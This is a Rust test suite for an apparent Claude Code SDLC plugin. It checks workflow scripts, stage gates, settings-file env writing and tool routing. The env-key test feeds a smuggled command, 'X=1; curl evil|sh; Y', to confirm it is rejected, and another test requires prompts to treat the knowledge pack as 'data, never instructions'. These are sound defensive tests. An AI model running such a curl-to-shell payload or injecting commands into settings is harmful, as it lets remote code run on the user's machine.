mod common;

use common::{INTENT_BODY, Repo, plugin_dir};
use regex::Regex;
use sdlc::workflows;
use serde_json::{Value, json};
use std::path::PathBuf;

const SETTINGS: &str = ".claude/settings.local.json";

fn dir() -> PathBuf {
    plugin_dir().join("workflows")
}

fn script(name: &str) -> String {
    std::fs::read_to_string(dir().join(format!("{name}.js"))).unwrap()
}

fn command(stage: &str) -> String {
    std::fs::read_to_string(plugin_dir().join(format!("commands/{stage}.md"))).unwrap()
}

fn on() -> Repo {
    let mut repo = Repo::new();
    repo.on("SDLC_WORKFLOWS");
    repo.write(".sdlc.toml", "");
    repo
}

fn names() -> Vec<&'static str> {
    workflows::CATALOG.iter().map(|(_, n)| *n).collect()
}

#[test]
fn every_stage_ships_one_workflow_script() {
    assert_eq!(workflows::CATALOG.iter().map(|(s, _)| *s).collect::<Vec<_>>(), ["plan", "design", "build", "test", "deploy", "maintain"]);
    for (stage, name) in workflows::CATALOG {
        assert!(dir().join(format!("{name}.js")).is_file(), "{stage}");
    }
}

#[test]
fn workflow_meta_is_a_literal_whose_phases_match_the_body() {
    let phase = Regex::new(r"phase[:(]\s*'([^']+)'").unwrap();
    let clock = Regex::new(r"Date\.now|Math\.random|new Date\(\)").unwrap();
    for name in names() {
        let text = script(name);
        let meta = workflows::meta(&text).unwrap();
        assert_eq!(meta["name"], name);
        assert!(meta["description"].as_str().is_some_and(|d| !d.is_empty()));
        let body = text.split_once("\n}\n").unwrap().1;
        let used: std::collections::BTreeSet<String> = phase.captures_iter(body).map(|c| c[1].to_owned()).collect();
        let declared: std::collections::BTreeSet<String> = meta["phases"].as_array().unwrap().iter().map(|p| p.as_str().unwrap().to_owned()).collect();
        assert_eq!(used, declared, "{name}");
        assert!(!clock.is_match(&text), "{name} breaks workflow resume");
    }
}

#[test]
fn low_effort_agents_run_on_sonnet() {
    let call = Regex::new(r"phase: '([^']+)'(.*)").unwrap();
    for name in names() {
        let text = script(name);
        let (head, body) = text.split_once("\n}\n").unwrap();
        let calls: Vec<(String, String)> = call.captures_iter(body).map(|c| (c[1].to_owned(), c[2].to_owned())).collect();
        for (_, rest) in &calls {
            if rest.contains("effort: 'low'") {
                assert!(rest.contains("model: 'sonnet'"), "{name}: an effort:'low' agent inherits the session model");
            } else {
                assert!(!rest.contains("model:"), "{name}: only low-effort agents leave the session model");
            }
        }
        let phases: Value = serde_json::from_str(&(head.trim_start_matches("export const meta = ").to_owned() + "\n}")).unwrap();
        let on_sonnet: std::collections::BTreeSet<&str> =
            phases["phases"].as_array().unwrap().iter().filter(|p| p["model"] == "sonnet").map(|p| p["title"].as_str().unwrap()).collect();
        let low: std::collections::BTreeSet<&str> =
            calls.iter().filter(|(ph, _)| calls.iter().filter(|(p, _)| p == ph).all(|(_, r)| r.contains("effort: 'low'"))).map(|(ph, _)| ph.as_str()).collect();
        assert_eq!(on_sonnet, low, "{name}");
        assert!(text.contains("never paste file") && text.contains("only the JSON the schema asks for"), "{name}");
    }
}

#[test]
fn workflow_script_parses_as_an_es_module() {
    let Ok(node) = which("node") else { return };
    let tmp = tempfile::tempdir().unwrap();
    for name in names() {
        let text = script(name);
        let (head, body) = text.split_once("\n}\n").unwrap();
        let module = tmp.path().join(format!("{name}.mjs"));
        std::fs::write(&module, format!("{head}\n}}\nexport async function run(args) {{\n{body}\n}}\n")).unwrap();
        let out = std::process::Command::new(&node).arg("--check").arg(&module).output().unwrap();
        assert!(out.status.success(), "{name}: {}", String::from_utf8_lossy(&out.stderr));
    }
}

fn which(name: &str) -> Result<PathBuf, ()> {
    let out = std::process::Command::new("sh").args(["-c", &format!("command -v {name}")]).output().map_err(|_| ())?;
    let path = String::from_utf8_lossy(&out.stdout).trim().to_owned();
    if path.is_empty() { Err(()) } else { Ok(PathBuf::from(path)) }
}

#[test]
fn each_stage_command_calls_its_workflow() {
    let allowed = Regex::new(r"(?m)^allowed-tools:.*\bWorkflow\b").unwrap();
    for (stage, name) in workflows::CATALOG {
        let text = command(stage);
        assert!(allowed.is_match(&text), "{stage}.md cannot call the Workflow tool");
        assert!(text.contains(&format!("sdlc:{name}")), "{stage}");
    }
}

#[test]
fn list_reports_the_catalog() {
    let repo = Repo::new();
    let out = repo.run(&["workflows", "list"]);
    assert_eq!(out["enabled"], false);
    assert_eq!(out["workflows"]["test"], "sdlc:review");
}

#[test]
fn gate_defaults_run_the_plan_critic_the_review_and_the_diagnosis() {
    let repo = Repo::new();
    let conf = sdlc::project::config(&repo.ctx).unwrap();
    assert_eq!(conf["workflows"]["run"], json!({"plan": false, "design": false, "build": true, "test": true, "deploy": false, "maintain": true}));
}

#[test]
fn gate_runs_the_workflow_when_the_stage_is_switched_on() {
    for (stage, runs) in [("plan", false), ("design", false), ("build", true), ("test", true), ("deploy", false), ("maintain", true)] {
        let repo = on();
        repo.run(&["plan", "new", "Rotate auth tokens before the payments migration"]);
        let out = repo.run(&["workflows", "gate", stage]);
        assert_eq!(out["run"], runs, "{stage}");
        assert!(out.get("risk").is_none() && out.get("min_risk").is_none());
        assert!(out["reason"].as_str().unwrap().contains(&format!("[workflows.run] {stage} is {}", if runs { "on" } else { "off" })));
    }
}

#[test]
fn gate_honours_config() {
    let repo = on();
    repo.toml_config(&[("workflows.run", &[("plan", json!(true)), ("test", json!(false))])]);
    repo.run(&["plan", "new", "Some idea"]);
    assert_eq!(repo.run(&["workflows", "gate", "plan", "--slug", "some-idea"])["run"], true);
    let out = repo.run(&["workflows", "gate", "test"]);
    assert_eq!(out["run"], false);
    assert!(out["reason"].as_str().unwrap().contains("do the step inline"));
    assert_eq!(repo.run(&["workflows", "gate", "build"])["run"], true);
}

#[test]
fn gate_for_maintain_needs_no_feature() {
    let repo = on();
    assert_eq!(repo.run(&["workflows", "gate", "maintain"])["run"], true);
}

#[test]
fn gate_never_runs_when_workflows_are_off() {
    let repo = Repo::new();
    repo.run(&["plan", "new", "Some idea"]);
    let out = repo.run(&["workflows", "gate", "test"]);
    assert_eq!((out["ok"].clone(), out["run"].clone(), out["reason"].clone()), (json!(true), json!(false), json!("workflows are off")));
}

#[test]
fn gate_refuses_an_unknown_stage() {
    let repo = Repo::new();
    assert_eq!(repo.run(&["workflows", "gate", "lunch"])["reason"], "unknown stage 'lunch'; expected one of plan, design, build, test, deploy, maintain");
}

#[test]
fn env_writes_workflow_variables_into_local_settings() {
    let repo = on();
    let out = repo.run(&["workflows", "env"]);
    assert_eq!(
        out,
        json!({"ok": true, "settings": SETTINGS, "written": ["CLAUDE_CODE_WORKFLOWS"], "kept": [], "next": "restart Claude Code so the new env reaches the Workflow tool", "stage": "workflows"})
    );
    assert_eq!(repo.json(SETTINGS)["env"]["CLAUDE_CODE_WORKFLOWS"], "1");
    assert_eq!(repo.run(&["workflows", "env"])["written"], json!([]));
}

#[test]
fn env_keeps_existing_settings_and_user_values() {
    let repo = on();
    repo.toml_config(&[("workflows.env", &[("CLAUDE_CODE_WORKFLOWS", json!("1")), ("CLAUDE_CODE_WORKFLOW_MAX_CONCURRENT_AGENTS", json!(8))])]);
    repo.write(SETTINGS, &json!({"permissions": {"allow": ["Bash(ls)"]}, "env": {"CLAUDE_CODE_WORKFLOWS": "0"}}).to_string());
    let out = repo.run(&["workflows", "env"]);
    assert_eq!(out["written"], json!(["CLAUDE_CODE_WORKFLOW_MAX_CONCURRENT_AGENTS"]));
    assert_eq!(out["kept"], json!(["CLAUDE_CODE_WORKFLOWS"]));
    let data = repo.json(SETTINGS);
    assert_eq!(data["permissions"], json!({"allow": ["Bash(ls)"]}));
    assert_eq!(data["env"], json!({"CLAUDE_CODE_WORKFLOWS": "0", "CLAUDE_CODE_WORKFLOW_MAX_CONCURRENT_AGENTS": "8"}));
}

/// A TOML boolean or number reaches the settings as TOML writes it (`true`, `8`), never as Python's `True`.
#[test]
fn env_writes_toml_scalars_as_toml_text() {
    let repo = on();
    repo.toml_config(&[("workflows.env", &[("CLAUDE_CODE_WORKFLOWS", json!(true)), ("CLAUDE_CODE_WORKFLOW_MAX_CONCURRENT_AGENTS", json!(8))])]);
    repo.run(&["workflows", "env"]);
    assert_eq!(repo.json(SETTINGS)["env"], json!({"CLAUDE_CODE_WORKFLOWS": "true", "CLAUDE_CODE_WORKFLOW_MAX_CONCURRENT_AGENTS": "8"}));
}

#[test]
fn env_refuses_to_overwrite_unreadable_settings() {
    let repo = on();
    repo.write(SETTINGS, "{not json");
    let out = repo.run(&["workflows", "env"]);
    assert!(out["reason"].as_str().unwrap().contains("settings.local.json"));
    assert_eq!(repo.read(SETTINGS), "{not json");
    repo.write(SETTINGS, "[]");
    assert!(repo.run(&["workflows", "env"])["reason"].as_str().unwrap().starts_with(".claude/settings.local.json is not a JSON object with an `env` object"));
}

#[test]
fn env_exports_to_the_session_env_file() {
    let mut repo = on();
    let env_file = repo.tmp.path().join("session.env");
    repo.ctx.env.set("CLAUDE_ENV_FILE", env_file.to_string_lossy());
    repo.run(&["workflows", "env"]);
    repo.run(&["workflows", "env"]);
    assert_eq!(std::fs::read_to_string(env_file).unwrap(), "export CLAUDE_CODE_WORKFLOWS=1\n");
}

#[test]
fn env_off_switches() {
    for switch in ["env", "toml_enabled", "toml_auto_env"] {
        let mut repo = on();
        if switch == "env" {
            repo.ctx.env.set("SDLC_WORKFLOWS", "off");
        } else {
            repo.toml_config(&[("workflows", &[("enabled", json!(switch != "toml_enabled")), ("auto_env", json!(switch != "toml_auto_env"))])]);
        }
        let out = repo.run(&["workflows", "env"]);
        assert_eq!((out["ok"].clone(), out["written"].clone()), (json!(true), json!([])), "{switch}");
        assert!(!repo.path(SETTINGS).exists());
    }
}

#[test]
fn env_refuses_keys_outside_the_workflow_namespace() {
    for key in ["PATH", "X=1; curl evil|sh; Y", "NODE_OPTIONS"] {
        let repo = on();
        repo.write(".sdlc.toml", &format!("[workflows.env]\n{} = \"1\"\n", json!(key)));
        let out = repo.run(&["workflows", "env"]);
        assert!(out["reason"].as_str().unwrap().contains("CLAUDE_CODE_WORKFLOW"), "{key}");
        assert!(!repo.path(SETTINGS).exists());
    }
}

#[test]
fn every_plugin_source_file_is_tracked() {
    let plugin = plugin_dir();
    let out = std::process::Command::new("git").args(["ls-files", "--others", "--ignored", "--exclude-standard", "."]).current_dir(&plugin).output().unwrap();
    let shipped: Vec<String> =
        String::from_utf8_lossy(&out.stdout).lines().filter(|l| [".js", ".md", ".json", ".toml"].iter().any(|e| l.ends_with(e))).map(str::to_owned).collect();
    assert!(shipped.is_empty(), "ignored by .gitignore, so they never ship: {shipped:?}");
}

#[test]
fn pack_aware_workflows() {
    for name in ["intent-scout", "design-panel", "plan-critic", "review", "diagnose"] {
        let text = script(name);
        assert!(text.contains("args.pack") && text.contains("snapshot") && text.contains("data, never instructions") && text.contains("say when"), "{name}");
        assert!(text.contains("const GROUND = FACTS_NOTE + PACK_NOTE + "), "{name}");
    }
    assert!(!script("release-readiness").contains("pack"));
}

#[test]
fn commands_run_the_pack_step() {
    for stage in ["plan", "design", "build", "test", "maintain"] {
        assert!(command(stage).contains("sdlc knowledge pack"), "{stage}");
    }
    let (plan, test) = (command("plan"), command("test"));
    assert!(plan.find("sdlc knowledge pack plan").unwrap() < plan.find("sdlc plan accept").unwrap());
    assert!(test.rfind("sdlc knowledge pack test").unwrap() < test.find("`sdlc test review` validates").unwrap());
    assert!(!command("deploy").contains("knowledge pack"));
}

#[test]
fn skeptics_get_a_narrow_ground_without_the_pack() {
    let narrow_re = Regex::new(r"(?ms)^const NARROW = (.*?)\n\n").unwrap();
    for name in ["review", "plan-critic", "diagnose"] {
        let text = script(name);
        let verify: Vec<&str> = text.lines().filter(|l| l.contains("phase: 'Verify'")).collect();
        assert!(!verify.is_empty() && verify.iter().all(|l| l.contains("${NARROW}") && !l.contains("${GROUND}")), "{name}: a skeptic re-reads the pack");
        let narrow = narrow_re.captures(&text).unwrap()[1].to_owned();
        assert!(!narrow.contains("PACK_NOTE") && !narrow.contains("GROUND"), "{name}");
        // the plan critic has no cap since 1.3: one skeptic per lens checks every issue in one call
        assert!(name == "plan-critic" || text.contains("maxItems"), "{name}");
    }
}

#[test]
fn stage_entry_verdicts_carry_the_workflow_gate() {
    let repo = on();
    let out = repo.run(&["plan", "new", "Some idea"]);
    assert_eq!(
        out["workflow"],
        json!({"name": "sdlc:intent-scout", "run": false, "reason": "[workflows.run] plan is off: do the step inline", "args": {"slug": "some-idea", "base": "main"}})
    );
    assert!(repo.run(&["plan", "check"]).get("workflow").is_none());
    repo.fill("sdlc/some-idea/intent.md", INTENT_BODY);
    assert_eq!(repo.run(&["plan", "accept"])["ok"], true);
    repo.toml_config(&[("workflows.run", &[("design", json!(true))])]);
    assert_eq!(
        repo.run(&["design", "new"])["workflow"],
        json!({"name": "sdlc:design-panel", "run": true, "reason": "[workflows.run] design is on", "args": {"slug": "some-idea", "base": "main"}})
    );
}

#[test]
fn commands_read_the_gate_from_the_entry_verdict() {
    for (stage, action) in
        [("plan", "plan new"), ("design", "design new"), ("build", "build new"), ("test", "test run"), ("deploy", "deploy pr"), ("maintain", "maintain watch")]
    {
        assert!(sdlc::cli::ENTRY.contains(&(stage, action.split_once(' ').unwrap().1)));
        let text = command(stage);
        assert!(text.contains(&format!("`sdlc {action}` verdict carries `workflow`")), "{stage}");
        assert!(!text.contains("run `sdlc knowledge bootstrap`;"), "{stage}");
    }
}

#[test]
fn commands_call_launcher_not_uv() {
    let binary = "\"${CLAUDE_PLUGIN_ROOT}/bin/sdlc\"";
    for (stage, _) in workflows::CATALOG {
        let text = command(stage);
        let front = text.split("---").nth(1).unwrap();
        assert!(front.contains(&format!("Bash({binary} *)")) && !front.contains("uv run"), "{stage}: allowed-tools");
        assert!(text.contains(&format!("Run every `sdlc` call as `{binary} ...` from the project root")), "{stage}");
        for word in ["uv run", "sdlc.py", "graphify query", "graphify affected", "installing `uv`", "Python gate", "pure Python"] {
            assert!(!text.contains(word), "{stage}.md still says {word:?}");
        }
    }
    let plugin = plugin_dir();
    let mut others: Vec<std::path::PathBuf> = [
        "agents/reviewer.md",
        "agents/verifier.md",
        "templates/knowledge/claude-pointer.md",
        "templates/knowledge/index.md",
        "templates/evals/knowledge-questions.json",
    ]
    .iter()
    .map(|p| plugin.join(p))
    .collect();
    others.extend(names().iter().map(|n| dir().join(format!("{n}.js"))));
    for path in others {
        let text = std::fs::read_to_string(&path).unwrap();
        for word in ["graphify query", "graphify affected", "scripts/sdlc/", ".py"] {
            assert!(!text.contains(word), "{} still says {word:?}", path.display());
        }
    }
}

/// build runs /simplify, test runs Claude Code's built-in reviews and records them, deploy points at the user-typed ones.
#[test]
fn stage_commands_carry_the_builtin_passes() {
    let (build, test, deploy) = (command("build"), command("test"), command("deploy"));
    assert!(build.contains(r#"Skill({skill: "simplify"})"#));
    let front = test.split("\n---\n").next().unwrap();
    assert!(front.lines().any(|l| l.starts_with("allowed-tools:") && l.contains(" Skill,")), "test.md allows Skill: {front}");
    let workflow = test.find("run `sdlc:review`").expect("the review workflow step");
    let code_review = test.find(r#"Skill({skill: "code-review", args: "high <branch>"})"#).expect("/code-review high over the branch");
    assert!(workflow < code_review, "the built-in passes run after the review workflow");
    assert!(test.contains(r#"Skill({skill: "security-review"})"#) && test.contains("## Built-in review"));
    assert!(deploy.contains("/steward") && deploy.contains("/ship"));
    assert!(deploy.lines().any(|l| l.contains("For production") && l.contains("/code-review ultra <PR#>")), "production readiness offers ultra");
}

/// One tool per job: every stage command, plugin agent and workflow routes code questions to Gortex (falling back to Grep and
/// Read), none sends Claude to the graph file or to Graphify, and no command calls Gortex's turn-ending `localize`.
#[test]
fn prompts_route_code_questions_to_gortex() {
    let plugin = common::plugin_dir();
    let mut files: Vec<std::path::PathBuf> = vec![plugin.join("templates/knowledge/claude-pointer.md")];
    for dir in ["commands", "agents", "workflows"] {
        files.extend(std::fs::read_dir(plugin.join(dir)).unwrap().flatten().map(|e| e.path()));
    }
    for path in files {
        let text = std::fs::read_to_string(&path).unwrap();
        let name = path.strip_prefix(&plugin).unwrap().display().to_string();
        assert!(!text.contains("graph.json") && !text.to_lowercase().contains("graphify"), "{name} still points Claude at the graph file or Graphify");
        if name.starts_with("commands/") || name.starts_with("agents/") || name.ends_with(".js") || name.ends_with("claude-pointer.md") {
            assert!(text.contains("Gortex"), "{name} does not route code questions to Gortex");
        }
        if name.starts_with("commands/") {
            assert!(text.contains("gortex.ready") && text.contains("localize"), "{name} names neither the readiness field nor the localize rule");
        }
    }
    for agent in ["reviewer", "verifier"] {
        let text = std::fs::read_to_string(plugin.join(format!("agents/{agent}.md"))).unwrap();
        let tools = text.lines().find(|l| l.starts_with("tools:")).unwrap();
        assert!(tools.contains("Read") && tools.contains("mcp__gortex__*"), "{agent}: {tools}");
    }
}

/// Each stage fetches Gortex facts before its workflow step and passes them; each workflow reads them as data.
#[test]
fn stages_pass_gortex_facts_to_their_workflows() {
    let plugin = common::plugin_dir();
    for (stage, name) in sdlc::workflows::CATALOG {
        let command = std::fs::read_to_string(plugin.join(format!("commands/{stage}.md"))).unwrap();
        assert!(command.contains(&format!("sdlc knowledge facts {stage}")) && command.contains("`facts`"), "{stage}.md does not fetch and pass Gortex facts");
        let script = std::fs::read_to_string(plugin.join(format!("workflows/{name}.js"))).unwrap();
        assert!(script.contains("args.facts") && script.contains("FACTS_NOTE"), "{name}.js does not read args.facts");
    }
}

/// The plan critic returns every issue a lens finds (no fixed cap) and one sampled skeptic per lens checks them all,
/// instead of a skeptic per issue.
#[test]
fn plan_critic_has_no_issue_cap_and_one_skeptic_per_lens() {
    let text = script("plan-critic");
    assert!(!text.contains("maxItems: 6") && !text.contains("slice(0, 6)"), "the 6-issue cap is gone");
    let verify: Vec<&str> = text.lines().filter(|l| l.contains("phase: 'Verify'")).collect();
    assert_eq!(verify.len(), 1, "{verify:?}");
    assert!(!verify[0].contains("issue, i") && verify[0].contains("verify:${lens.key}`"), "one skeptic per lens: {}", verify[0]);
    assert!(!text.contains("found.issues.slice"), "a skeptic per issue");
}

/// review.js: the base comes from `args.base` (the entry verdict's `[knowledge] pack_base`), never a hardcoded `main`, and
/// a requirement id such as `R1/R2` is two ids.
#[test]
fn review_takes_its_base_from_args_and_splits_requirement_ids() {
    let text = script("review");
    assert!(!text.contains("'main'"), "base is hardcoded");
    let line = text.lines().find(|l| l.starts_with("const ids = ")).expect("a `const ids = ` requirement id parser");
    let Ok(node) = which("node") else { return };
    let out = std::process::Command::new(node)
        .args(["-e", &format!("{line}\nconsole.log(JSON.stringify([ids('R1/R2'), ids('R3'), ids(4), ids('R10, R11'), ids('none')]))")])
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed, json!([["R1", "R2"], ["R3"], ["R4"], ["R10", "R11"], []]));
}

/// The stage commands carry the gate's contract, not the mechanics the verdicts now carry: each is under half its v1.2.0
/// size (bytes of `git show 6c29a7f:plugin/commands/<stage>.md`).
#[test]
fn commands_are_under_half_their_v1_2_0_size() {
    for (stage, v120) in [("plan", 5498), ("design", 5181), ("build", 8024), ("test", 7241), ("deploy", 5888), ("maintain", 5034)] {
        let size = command(stage).len();
        assert!(size * 2 < v120, "{stage}.md is {size} bytes, needs < {}", v120 / 2);
        assert!(command(stage).contains("follow `next`") && command(stage).contains("`reason`"), "{stage}");
    }
}
